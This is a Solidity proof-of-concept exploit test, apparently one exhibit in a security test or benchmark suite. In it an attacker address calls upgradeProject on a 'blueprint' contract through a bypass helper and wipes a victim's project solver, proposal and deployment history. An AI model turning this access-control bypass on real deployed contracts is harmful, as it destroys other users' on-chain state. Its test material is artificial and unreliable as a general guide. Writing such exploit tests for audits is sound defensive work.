// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L06_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77A);

    function _setupDeployment() internal returns (bytes32 reqId) {
        vm.prank(VICTIM);
        reqId = blueprint.createProjectIDAndDeploymentRequest(projectId, "base64Proposal", "serverURL");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, reqId);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof");
    }

    function _assertBefore(bytes32 reqId) internal view {
        (address solver, bytes32 prop, bytes32[] memory deps) = blueprint.getProjectInfo(projectId);
        assertEq(solver, address(0), "unexpected solver before");
        assertEq(prop, bytes32(0), "unexpected proposal before");
        assertEq(deps.length, 1, "deployment history missing before");
        assertEq(blueprint.getDeploymentProof(reqId), "proof", "proof missing before");
    }

    function _assertAfter() internal view {
        (address solver, bytes32 prop, bytes32[] memory deps) = blueprint.getProjectInfo(projectId);
        assertEq(solver, address(0), "solver not reset");
        assertEq(prop, bytes32(0), "proposal not reset");
        assertEq(deps.length, 0, "deployment history not cleared");
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 reqId = _setupDeployment();
        _assertBefore(reqId);

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("attackerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        _assertAfter();
    }
}
